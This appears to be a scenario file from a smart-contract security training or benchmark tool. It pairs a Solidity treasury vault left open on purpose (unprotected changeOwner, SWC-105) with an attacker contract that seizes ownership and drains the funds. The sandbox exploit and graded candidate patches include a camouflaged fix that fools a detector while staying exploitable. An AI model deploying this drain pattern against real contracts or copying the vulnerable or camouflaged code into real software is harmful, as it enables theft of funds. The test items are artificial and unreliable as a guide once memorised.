import type { ExploitResult } from '../types';
import { Sandbox, type CompiledContract } from '../evm/sandbox';
import { formatEth } from '../util/text';
import { candidate, edit, gained, type RegressionCheck, type ScenarioDefinition } from './definition';

const ID = 'unprotected-vault';

const SOURCE = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @title CofreTesouraria — reserva de ETH de um protocolo
/// @notice Só o responsável (owner) retira a reserva; a chave do responsável pode ser trocada (rotação).
contract CofreTesouraria {
    /// Responsável pelo cofre.
    address public owner;

    modifier onlyOwner() {
        require(msg.sender == owner, "apenas o responsavel");
        _;
    }

    constructor() {
        owner = msg.sender;
    }

    /// Recebe aportes em ETH.
    receive() external payable {}

    /// Troca o responsável pelo cofre (rotação de chaves).
    function changeOwner(address newOwner) external {
        require(newOwner != address(0), "endereco invalido");
        owner = newOwner;
    }

    /// Retira toda a reserva para \`to\`.
    function withdrawAll(address payable to) external onlyOwner {
        (bool ok, ) = to.call{value: address(this).balance}("");
        require(ok, "falha na retirada");
    }
}
`;

const ATTACKER = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface ICofreTesouraria {
    function changeOwner(address newOwner) external;
    function withdrawAll(address payable to) external;
}

/// @notice Toma a posse do cofre e retira a reserva numa única transação.
contract Sequestrador {
    function sequestrar(address cofre) external {
        ICofreTesouraria(cofre).changeOwner(address(this));
        ICofreTesouraria(cofre).withdrawAll(payable(msg.sender));
    }
}
`;

const CHANGE_OWNER = `    function changeOwner(address newOwner) external {
        require(newOwner != address(0), "endereco invalido");
        owner = newOwner;
    }`;

const CORRECT = edit(SOURCE, [
  ['    function changeOwner(address newOwner) external {', '    function changeOwner(address newOwner) external onlyOwner {'],
]);

const CAMOUFLAGED = edit(SOURCE, [
  [
    CHANGE_OWNER,
    `    function changeOwner(address newOwner) external {
        // O responsável atual pode indicar o sucessor, e o sucessor pode assumir a posse.
        require(msg.sender == owner || msg.sender == newOwner, "apenas o responsavel");
        require(newOwner != address(0), "endereco invalido");
        owner = newOwner;
    }`,
  ],
]);

const BREAKS = edit(SOURCE, [
  [
    CHANGE_OWNER,
    `    function changeOwner(address) external pure {
        // Troca de responsável desativada para eliminar o risco de sequestro.
        revert("troca de responsavel desativada");
    }`,
  ],
]);

const DOES_NOT_COMPILE = edit(SOURCE, [
  [
    '        require(newOwner != address(0), "endereco invalido");\n',
    '        require(msg.sender = owner, "apenas o responsavel");\n        require(newOwner != address(0), "endereco invalido");\n',
  ],
]);

async function exploit(
  victim: CompiledContract,
  attacker: CompiledContract,
  target: ExploitResult['target'],
): Promise<ExploitResult> {
  const sb = await Sandbox.create();
  const owner = await sb.account('cofre:responsavel', 1);
  const protocol = await sb.account('cofre:protocolo', 100);
  const thief = await sb.account('cofre:atacante', 0);
  const log: string[] = [];

  const vault = await sb.deploy(owner, victim);
  if (!vault.address) throw new Error(`deploy do CofreTesouraria falhou: ${vault.outcome.reason}`);
  await sb.sendEth(protocol, vault.address, 50);
  const victimBefore = await sb.balanceEth(vault.address);
  log.push(`O protocolo deposita ${formatEth(victimBefore)} de reserva no CofreTesouraria.`);

  const thiefBefore = await sb.balanceEth(thief);
  const kidnapper = await sb.deploy(thief, attacker);
  if (!kidnapper.address) throw new Error(`deploy do Sequestrador falhou: ${kidnapper.outcome.reason}`);
  log.push('O atacante implanta o contrato Sequestrador e chama sequestrar(): changeOwner() e, em seguida, withdrawAll().');
  const tx = await sb.transact(thief, kidnapper.address, attacker.abi, 'sequestrar', [vault.address]);

  const victimAfter = await sb.balanceEth(vault.address);
  const profit = gained(await sb.balanceEth(thief), thiefBefore);
  log.push(tx.ok ? 'changeOwner() aceitou o novo dono sem checar quem pediu; o novo "dono" retirou a reserva.' : `A transação de ataque reverteu: ${tx.reason}.`);
  log.push(`Resultado: CofreTesouraria ${formatEth(victimBefore)} → ${formatEth(victimAfter)}; lucro do atacante: ${formatEth(profit)}.`);
  return {
    target,
    succeeded: profit > 0,
    reverted: !tx.ok,
    victim: 'CofreTesouraria',
    victimBalanceBeforeEth: victimBefore,
    victimBalanceAfterEth: victimAfter,
    attackerProfitEth: profit,
    log,
  };
}

async function regression(victim: CompiledContract): Promise<RegressionCheck[]> {
  const sb = await Sandbox.create();
  const owner = await sb.account('cofre:responsavel', 1);
  const newKey = await sb.account('cofre:nova-chave', 1);
  const protocol = await sb.account('cofre:protocolo', 100);
  const treasury = await sb.account('cofre:tesouraria', 0);
  const checks: RegressionCheck[] = [];
  const vault = await sb.deploy(owner, victim);
  if (!vault.address) return [{ name: 'Implantar o CofreTesouraria', ok: false, detail: vault.outcome.reason ?? 'falhou' }];
  const at = vault.address;

  const deposit = await sb.sendEth(protocol, at, 50);
  const held = await sb.balanceEth(at);
  checks.push({
    name: 'Aporte de 50 ETH chega ao cofre',
    ok: deposit.ok && held === 50,
    detail: deposit.ok ? `cofre guarda ${formatEth(held)}` : `aporte recusado: ${deposit.reason}`,
  });

  const rotate = await sb.transact(owner, at, victim.abi, 'changeOwner', [newKey]);
  let current: unknown = null;
  try {
    current = await sb.read(at, victim.abi, 'owner');
  } catch {
    // getter ausente: o check abaixo falha
  }
  checks.push({
    name: 'O responsável troca a própria chave (rotação)',
    ok: rotate.ok && typeof current === 'string' && current.toLowerCase() === newKey.toLowerCase(),
    detail: rotate.ok ? `owner() = ${String(current)}` : `rotação recusada: ${rotate.reason}`,
  });

  const oldKey = await sb.transact(owner, at, victim.abi, 'withdrawAll', [owner]);
  checks.push({
    name: 'A chave antiga perde o acesso à reserva',
    ok: !oldKey.ok,
    detail: oldKey.ok ? 'a chave antiga ainda conseguiu retirar' : `recusado: ${oldKey.reason}`,
  });

  const treasuryBefore = await sb.balanceEth(treasury);
  const withdraw = await sb.transact(newKey, at, victim.abi, 'withdrawAll', [treasury]);
  const received = gained(await sb.balanceEth(treasury), treasuryBefore);
  checks.push({
    name: 'A nova chave retira a reserva para a tesouraria',
    ok: withdraw.ok && received === 50,
    detail: withdraw.ok ? `tesouraria recebeu ${formatEth(received)}` : `retirada recusada: ${withdraw.reason}`,
  });
  return checks;
}

export const unprotectedVault: ScenarioDefinition = {
  attackerContractName: 'Sequestrador',
  exploit,
  regression,
  scenario: {
    id: ID,
    title: 'Cofre da Tesouraria',
    subtitle: 'Troca de dono sem controle de acesso — qualquer um assume o cofre',
    swcId: 'SWC-105',
    vulnerabilityClass: 'Controle de acesso ausente',
    description:
      'Cofre de reserva cuja retirada é protegida por onlyOwner — mas a função que troca o dono não tem controle de ' +
      'acesso. Quem chamar changeOwner() vira o dono e pode retirar tudo (saque de Ether desprotegido, SWC-105).',
    story:
      'Um protocolo guarda 50 ETH de reserva num cofre "protegido". O atacante não quebra a proteção da retirada: ' +
      'ele simplesmente se nomeia dono — e, na mesma transação, retira a reserva inteira.',
    filename: 'CofreTesouraria.sol',
    contractName: 'CofreTesouraria',
    source: SOURCE,
    attackerSource: ATTACKER,
    candidates: [
      candidate(
        ID,
        'correct',
        'onlyOwner na troca de dono',
        'Aplica o modificador onlyOwner a changeOwner(): só o responsável atual troca a chave. Compila, o detector não ' +
          'acusa, o sequestro falha e a rotação legítima de chaves continua funcionando.',
        CORRECT,
      ),
      candidate(
        ID,
        'camouflaged',
        'Sucessor pode assumir (camuflada)',
        'Exige msg.sender == owner OU msg.sender == newOwner — parece uma passagem de posse em duas etapas. O detector vê ' +
          'a comparação com msg.sender e considera a função protegida; na EVM, o atacante passa o próprio endereço como ' +
          'newOwner e continua sequestrando o cofre.',
        CAMOUFLAGED,
      ),
      candidate(
        ID,
        'breaks_functionality',
        'Desativa a troca de dono',
        'changeOwner() passa a sempre reverter. O sequestro falha e o detector fica satisfeito, mas a rotação de chaves — ' +
          'funcionalidade legítima de segurança operacional — deixa de existir.',
        BREAKS,
      ),
      candidate(
        ID,
        'does_not_compile',
        'Atribuição no lugar de comparação',
        'Escreve require(msg.sender = owner, …) — uma atribuição onde deveria haver comparação. O compilador rejeita a correção.',
        DOES_NOT_COMPILE,
      ),
      candidate(
        ID,
        'unchanged',
        'Sem alteração',
        'Devolve o contrato original. Controle: o detector ainda acusa a troca de dono desprotegida e o sequestro ainda funciona.',
        SOURCE,
      ),
    ],
  },
};
